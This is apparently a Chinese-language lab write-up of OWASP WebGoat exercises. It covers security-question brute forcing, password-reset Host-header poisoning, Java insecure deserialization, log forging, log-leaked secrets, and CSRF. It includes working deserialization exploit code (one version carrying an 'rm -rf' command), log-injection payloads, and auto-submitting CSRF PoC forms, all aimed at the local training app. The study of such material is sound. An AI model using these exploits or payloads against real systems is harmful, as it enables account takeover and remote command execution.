### lesson 4 Security questions安全问题 爆破密保

---

> 这些安全问题(s)应被视为与相同级别的安全，这是应用于储存密码在数据库

**题目：**
抓包，发现颜色是以post传参的securityQuestion

![image.png](./images/74.webp)

gpt生成颜色字典，爆破

![](./images/75.webp)

存在网络错误，所以需要多爆破几次

![image.png](./images/76.webp)

![image.png](./images/77.webp)

![image.png](http://127.0.0.1:58788/assets/network-asset-202411242101544-20250406213539-i0723jo.png)

**代码审计**
`COLORS`映射表直接硬编码在代码

![image.png](http://127.0.0.1:58788/assets/network-asset-202411242112512-20250406213539-vda63ym.png)

```java
String securityQuestion = (String) json.getOrDefault("securityQuestion", "");
String username = (String) json.getOrDefault("username", "");
```

其中，`getOrDefault`

![image.png](./images/78.webp)

返回 key 相映射的的 value，如果没有返回defaultValue

### lesson 5

---

If you have to pick a security question, we recommend not answering them truthfully.如果你必须选择一个安全问题，我们建议不回答它们如实。

### lesson 6 the password reset link 密码重置链接

---

**题目**

> Try to reset the password of Tom ([tom@webgoat-cloud.org](mailto:tom@webgoat-cloud.org)) to your own choice and login as Tom with that password. Note: it is not possible to use OWASP ZAP for this lesson, also browsers might not work, command line tools like `curl` and the like will be more successful for this attack.尝试将汤姆 ([tom@webgoat-cloud.org](mailto:tom@webgoat-cloud.org)) 的密码重设为您自己选择的密码，并用该密码以汤姆的身份登录。注意：本课不可能使用 OWASP ZAP，浏览器也可能不起作用，curl 等命令行工具在本攻击中会更成功。
> Tom always resets his password immediately after receiving the email with the link.汤姆总是在收到带有链接的电子邮件后立即重设密码。

在Forgot your password?处，抓包

![image.png](http://127.0.0.1:58788/assets/network-asset-202411242133061-20250406213540-gi5tdrt.png)

该host让`tom@webgoat-cloud.org`的重置链接发到webwolf中，也是就9090端口

> **​`Host`​**​**头**：指定目标服务器的域名和端口号，用于告诉服务器当前请求是发往哪个具体主机的。

在webWolf中的incoming requests中找到传入请求。
在 WebWolf 的传入请求中，我们将获得Tom点击的链接

![image.png](./images/79.webp)

此时，我们将获取的链接的套接字改为webgoat的套接字，即

```
http://127.0.0.1:8080/WebGoat/PasswordReset/reset/reset-password/8c180843-8fb6-4a2d-a366-de4db9f8b0b9

# http://127.0.0.1:8080/WebGoat/ + PasswordReset/reset/reset-password/8c180843-8fb6-4a2d-a366-de4db9f8b0b9
```

然后更改密码，再以tom的身份登录即可

**代码审计**

![image.png](./images/80.webp)

- host 的值是Request 包中的 host 值
- if语句判断 host 当中是否存在 WebWlof 服务对应的端口与 Host

# (A8) Software & Data Integrity

---

## lesson 3 The Simplest Exploit

---

#### 简单的反序列化漏洞示例

```java
InputStream is = request.getInputStream();
ObjectInputStream ois = new ObjectInputStream(is);
AcmeObject acme = (AcmeObject)ois.readObject();
```

它期待一个 AcmeObject 对象，但会在转换之前执行 readObject()。如果攻击者找到了在 readObject() 中执行危险操作的适当类，他就可以序列化该对象并强制存在漏洞的应用程序执行这些操作。

#### Class included in ClassPath类路径中包含的类

攻击者需要在类路径中找到一个支持序列化并在 readObject() 中执行危险操作的类。

```java
package org.dummy.insecure.framework;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.ObjectInputStream;
import java.io.Serializable;
import java.time.LocalDateTime;

public class VulnerableTaskHolder implements Serializable {

        private static final long serialVersionUID = 1;

        private String taskName;
        private String taskAction;
        private LocalDateTime requestedExecutionTime;

        public VulnerableTaskHolder(String taskName, String taskAction) {
                super();
                this.taskName = taskName;
                this.taskAction = taskAction;
                this.requestedExecutionTime = LocalDateTime.now();
        }

        private void readObject( ObjectInputStream stream ) throws Exception {
        //deserialize data so taskName and taskAction are available
                stream.defaultReadObject();

                //blindly run some code. #code injection
                Runtime.getRuntime().exec(taskAction);
     }
}
```

可利用是因为重写了readObject方法
exp

```java
VulnerableTaskHolder go = new VulnerableTaskHolder("delete all", "rm -rf somefile");

ByteArrayOutputStream bos = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(bos);
oos.writeObject(go);
oos.flush();
byte[] exploit = bos.toByteArray();
```

执行位置在：taskAction，执行rm -rf somefile 的操作

### lesson5

---

题目要求：尝试更改此序列化对象，以便将页面响应延迟整整 5 秒钟

![image.png](./images/81.webp)

**代码审计**

```java
public class InsecureDeserializationTask extends AssignmentEndpoint {

  @PostMapping("/InsecureDeserialization/task")
  @ResponseBody
  public AttackResult completed(@RequestParam String token) throws IOException {
    String b64token;
    long before;
    long after;
    int delay;

    b64token = token.replace('-', '+').replace('_', '/');

    try (ObjectInputStream ois =
        new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
      before = System.currentTimeMillis();
      Object o = ois.readObject();
      if (!(o instanceof VulnerableTaskHolder)) {
        if (o instanceof String) {
          return failed(this).feedback("insecure-deserialization.stringobject").build();
        }
        return failed(this).feedback("insecure-deserialization.wrongobject").build();
      }
      after = System.currentTimeMillis();
    } catch (InvalidClassException e) {
      return failed(this).feedback("insecure-deserialization.invalidversion").build();
    } catch (IllegalArgumentException e) {
      return failed(this).feedback("insecure-deserialization.expired").build();
    } catch (Exception e) {
      return failed(this).feedback("insecure-deserialization.invalidversion").build();
    }

    delay = (int) (after - before);
    if (delay > 7000) {
      return failed(this).build();
    }
    if (delay < 3000) {
      return failed(this).build();
    }
    return success(this).build();
  }
}
```

token经过了一个特殊字符替代，然后base64解码，得到的值进行readObject反序列化。

> `instanceof()` 是一个二元操作符，用于测试一个对象是否是某个类的实例，或者是否实现了某个接口

判断是否为`VulnerableTaskHolder`的实例

在`VulnerableTaskHolder`类中找到重写的readObject()

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261212198-20250406213541-euzgmfy.png)

该方法直接调用Runtime.getRuntime().exec()，参数为taskAction

该taskAction参数在构造参数中直接传入

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261215190-20250406213541-gw2d009.png)

所以该参数可控

exp，在VulnerableTaskHolder的同级目录下

```java
package org.dummy.insecure.framework;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;

public class Attack {
    static public void main(String[] args){
        try{
            VulnerableTaskHolder go = new VulnerableTaskHolder("ping", "ping -n 6 127.0.0.1");
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            ObjectOutputStream oos = new ObjectOutputStream(bos);
            oos.writeObject(go);
            oos.flush();
            byte[] exploit = bos.toByteArray();
            String exp = Base64.getEncoder().encodeToString(exploit);
            System.out.println(exp);
        } catch (Exception e){

        }
    }
}
```

一开始用sleep来打，但是出现sleep找不到对应文件的问题，于是使用ping

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261247464-20250406213541-460gbtn.png)

可以使用sleep或ping

![image.png](./images/82.webp)

# (A9) Security Logging Failures

---

## Logging Security 日志安全

---

### lesson2

---

本挑战的目标是让用户名 “admin ”看起来成功登录。

payload

```
normal_user\n[INFO] admin accessed the system
```

日志伪造攻击

但实测下来，payload为

```
# 在username位置上
admin
```

就能通过

**代码审计**

![image.png](./images/83.webp)

- 把`\n`替换为`<br/>`
- 比较字符串中 `"<br/>"` 和 `"admin"` 出现的索引位置
  - `indexOf("<br/>")` 返回 `username` 字符串中首次出现 `"<br/>"` 的位置（从 0 开始计数，数到出现位置）
  - 如果 `"<br/>"` 不存在，`indexOf` 会返回 `-1`
  - admin同理

这也解释了为什么payload为admin就能直接通过
因为`"<br/>"`的值为-1，admin出现了，值为0，-1 < 0

再来解释一下为什么日志伪造攻击payload生效
看这个demo

```java
package org.dummy.insecure.framework;

public class test {
    static public void main(String[] args) {
        String username;
        username = "normal_user\n[INFO] admin accessed the system";
//        username = "admin";
        username = username.replace("\n", "<br/>");
        System.out.println(username);
        System.out.println(username.indexOf("<br/>"));
        System.out.println(username.indexOf("admin"));
    }
}
```

运行结果为

```
normal_user<br/>[INFO] admin accessed the system
11
23
```

所以其实后端的检查机制只需要admin在`<br/>`之后即可成功

> 和日志伪造没什么关系hhhh

### lesson 3

---

当用户试图欺骗日志时，日志欺骗就会成为一个问题。除表单发布外，还有其他多种方法可以做到这一点。比如 URL 参数或伪造的 JSON 有效负载。

1、应用适当的输入过滤
2、确保您可以建立源真实性并实施完整性控制以检测日志篡改。
3、确保用户无法从任何通道注入日志
4、确保日志存储受到保护

### lesson 4 log-bleeding

---

本挑战的目标是在 WebGoat 服务器的应用程序日志中找到秘密，以便以管理员用户身份登录。
请注意，我们试图 “保护 ”它。您能解码吗？

在启动程序中

![image.png](./images/84.webp)

base64 decode

```
OTdjYzhhNjEtMGNhMC00NjI3LWJjNDItZDliNTllYTA0M2Q1

97cc8a61-0ca0-4627-bc42-d9b59ea043d5
```

有个比较坑的点
username是Admin而非admin

**代码审计**

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261345822-20250406213542-xwwmq5a.png)

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261346443-20250406213542-4p4eafi.png)

很直接了

> 最好将应用程序（调试）日志与 SEM 日志和审计日志区分开来，以便于应用程序输出、在企业内部存储和处理日志

# (A10) Server-side Request Forgery 服务器端请求伪造

---

## Cross-Site Request Forgeries跨站请求伪造

---

- csrf 构造 payload 然后诱导受害者点击，从而利用受害者的身份去做一些事情。
- ssrf 请求是服务端发起的,通常有的功能会存在从第三方的链接等获取资源，但是如果没有对资源来源进行一个限定那么就可以导致我们可以利用服务端来请求他本地或者他其中的内网信息

### lesson 2Basic Get CSRF Exercise基本获取 CSRF 练习

---

使用burpsuite中的CSRF POC 功能，生成一个payload

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="http://127.0.0.1:8080/WebGoat/csrf/basic-get-flag" method="POST">
      <input type="hidden" name="csrf" value="true" />
      <input type="hidden" name="submit" value="�&#143;&#144;�&#164;" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

保存，本地打开，点击链接，得到flag

![image.png](./images/85.webp)

**代码审计**

![image.png](./images/86.webp)

- 检查机制是令 referer ！= host

### lesson 4 Post a review on someone else’s behalf

---

该页面通常模拟用户对帖子的评论和评分。我们的任务是从另一台主机上提交该评论和评分

和上文类似，payload为

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="http://127.0.0.1:8080/WebGoat/csrf/review" method="POST">
      <input type="hidden" name="reviewText" value="aadsdaddasd" />
      <input type="hidden" name="stars" value="1" />
      <input type="hidden" name="validateReq" value="2aa14227b9a13d0bede0388a7fba9aa9" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### lesson4

---

现在，大多数框架都默认支持防止 CSRF。例如，在 Angular 中，拦截器默认从 Cookie 中读取令牌 XSRF-TOKEN，并将其设置为 HTTP 标头 X-XSRF-TOKEN。由于只有在您的域上运行的代码才能读取 cookie，因此后端可以确定 HTTP 请求来自您的客户端应用程序，而不是攻击者。

为了实现这一功能，后端服务器会在 Cookie 中设置标记。由于 Cookie 的值应由 Angular（JavaScript）读取，因此不应将此 Cookie 标记为 http-only 标志。在每次向服务器发出请求时，Angular 都会将令牌作为 HTTP 标头放入 X-XSRF-TOKEN 中。服务器可以验证这两个令牌是否匹配，这将确保服务器的请求是在同一域上运行的。

### lesson 7 CSRF and content-type

---

您需要从另一个源进行调用（WebWolf 可以提供帮助），实现将以下 JSON 消息 POST 到我们的端点

> CORS 策略是一种机制，它告诉浏览器，如果请求不是来自同一源，何时允许访问特定资源。基本上，当请求从服务器域以外的不同域托管的网站发出时，服务器需要在响应中包含一个额外的标头（Access-Control-Allow-Origin），说明可以访问该资源。浏览器会执行这一策略。
>
> 预检： 在实际请求之前，浏览器会询问网络服务器该请求是否安全。简单请求不会触发 CORS 预检
>
> 不会触发的请求类型：
>
> - application/x-www-form-urlencoded
> - multipart/form-data
> - text/plain

已知存在cors，我们使用不会触发的请求类型
payload

```html
<html>
  <body>
  <form action=http://localhost:8080/WebGoat/csrf/feedback/message  method=post enctype="text/plain" >
   <input name= ' {"name": "WebGoat", "email": "webgoat@webgoat.org", "content": "WebGoat is the best!!", "ignore_me":" ' value='test"}' type='hidden'>
   <input type='submit' value='Submit'>

  </form>
  </body>
</html>
```

运行

![image.png](http://127.0.0.1:58788/assets/network-asset-202411261519780-20250406213543-b69u6r6.png)

填进去即可

### lesson8 Login CSRF attack登录 CSRF 攻击

---

新建一个账户即可

## ssrf 服务器端请求伪造

---

在服务器端请求伪造（SSRF）攻击中，攻击者可以滥用服务器上的功能来读取或更新内部资源。攻击者可以提供或修改 URL，让服务器上运行的代码读取或提交数据。此外，通过仔细选择 URL，攻击者还可以读取 AWS 元数据等服务器配置，连接到启用 HTTP 的数据库等内部服务，或对无意暴露的内部服务执行发布请求。

### lesson 2 Find and modify the request to display Jerry

---

检查浏览器向服务器发送的内容，并调整请求以从服务器获取其他内容。

![image.png](./images/87.webp)

### lesson 3

---

![image.png](./images/88.webp)

> 感觉这两个题都不算是ssrf
